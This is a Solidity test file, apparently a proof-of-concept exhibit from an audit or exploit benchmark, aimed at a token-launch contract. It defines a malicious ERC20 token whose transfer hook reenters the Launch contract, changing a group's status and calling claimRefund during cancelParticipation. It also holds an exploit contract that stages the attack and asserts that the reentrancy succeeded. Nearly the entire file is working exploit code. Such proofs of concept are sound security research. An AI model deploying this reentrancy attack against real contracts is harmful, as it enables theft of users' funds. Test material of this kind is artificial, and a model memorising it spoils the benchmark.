// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract MaliciousToken_441_L03_r3 {
    string public name = "Malicious";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public launchAddr;
    bytes32 public groupId;
    bytes public claimData;
    bool public callbackEnabled;
    bool public callbackSucceeded;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        if (callbackEnabled && launchAddr != address(0)) {
            callbackEnabled = false;
            (bool ok1,) = launchAddr.call(
                abi.encodeWithSelector(Launch.setLaunchGroupStatus.selector, groupId, LaunchGroupStatus.COMPLETED)
            );
            (bool ok2,) = launchAddr.call(claimData);
            callbackSucceeded = ok1 && ok2;
        }
    }

    function arm(address _launch, bytes32 _groupId, bytes calldata _claimData) external {
        launchAddr = _launch;
        groupId = _groupId;
        claimData = _claimData;
        callbackEnabled = true;
        callbackSucceeded = false;
    }
}

contract Exploit_441_L03_r3 is ExhibitHarness {
    MaliciousToken_441_L03_r3 mal;
    address attacker = address(0xBEEF);
    bytes32 constant ATTACK_PART_ID = "attackPartId00000000000000000001";
    bytes32 constant ATTACK_USER_ID = "attackUserId00000000000000000001";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(launch));

        _setupLaunchGroup();

        mal = new MaliciousToken_441_L03_r3();
        _attacker(address(mal));
        _measureToken(address(mal));

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(mal),
            CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );

        vm.prank(admin.addr);
        launch.grantRole(MANAGER_ROLE, address(mal));

        mal.mint(attacker, 10000e18);

        _participate();
        _armCallback();
        _cancel();

        assertTrue(mal.callbackSucceeded(), "reentrancy blocked");
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACK_PART_ID,
            userId: ATTACK_USER_ID,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(mal),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        mal.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _armCallback() private {
        ClaimRefundRequest memory claimReq = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACK_PART_ID,
            userId: ATTACK_USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory claimSig = _signRequest(abi.encode(claimReq));
        bytes memory claimData = abi.encodeWithSelector(
            Launch.claimRefund.selector, claimReq, claimSig
        );
        mal.arm(address(launch), testLaunchGroupId, claimData);
    }

    function _cancel() private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACK_PART_ID,
            userId: ATTACK_USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.cancelParticipation(req, sig);
    }
}
